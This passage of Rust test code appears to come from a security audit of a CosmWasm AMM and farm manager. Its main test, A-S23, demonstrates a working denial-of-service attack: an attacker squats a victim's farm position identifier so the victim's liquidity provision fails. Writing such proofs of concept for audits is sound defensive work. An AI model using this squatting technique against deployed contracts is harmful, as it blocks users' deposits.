                ask_asset: coin(1_000_000, "uluna"),
                offer_asset_denom: "uwhale".to_string(),
                pool_identifier: p.clone(),
            },
        )
        .unwrap();
    let fwd = h.simulate(&p, coin(rev.offer_amount.u128(), "uwhale"), "uluna");
    println!("reverse offer {} -> forward return {}", rev.offer_amount, fwd.return_amount);
    assert!(fwd.return_amount.u128() < 950_000);
}

/// A-S23: farm position identifiers are global. Anyone can pre-create "u-<id>"; a victim's
/// ProvideLiquidity with lock_position_identifier "<id>" then reverts with Unauthorized.
#[test]
fn hunt_as23_lock_position_identifier_squatting() {
    let mut h = H::new(big_balances());
    let p = h.create_pool(0, &["uwhale", "uluna"], vec![6, 6], zero_fees(), PoolType::ConstantProduct, "sq");
    h.provide(1, &p, vec![coin(1_000_000_000, "uwhale"), coin(1_000_000_000, "uluna")], None, None, None).unwrap();
    // attacker (user 1) locks a little LP under the victim's intended id
    h.provide(1, &p, vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna")], None, Some(86_400), Some("u-victim".to_string()))
        .unwrap_or_else(|_| panic!());
    // fm stores it as "u-u-victim"; the victim passes "u-victim" (the stored form of "victim")
    // -> use a direct farm-manager position to squat the exact id instead
    let lp = h.lp(&p);
    let att = h.users[3].clone();
    h.provide(3, &p, vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna")], None, None, None).unwrap();
    let bal = h.bal(3, &lp);
    h.app
        .execute_contract(
            att,
            h.fm.clone(),
            &amm::farm_manager::ExecuteMsg::ManagePosition {
                action: amm::farm_manager::PositionAction::Create {
                    identifier: Some("victim".to_string()),
                    unlocking_duration: 86_400,
                    receiver: None,
                },
            },
            &[coin(bal, lp)],
        )
        .unwrap();
    let r = h.provide(2, &p, vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna")], None, Some(86_400), Some("u-victim".to_string()));
    let e = format!("{:?}", r.unwrap_err());
    assert!(e.contains("Unauthorized"), "{e}");
}
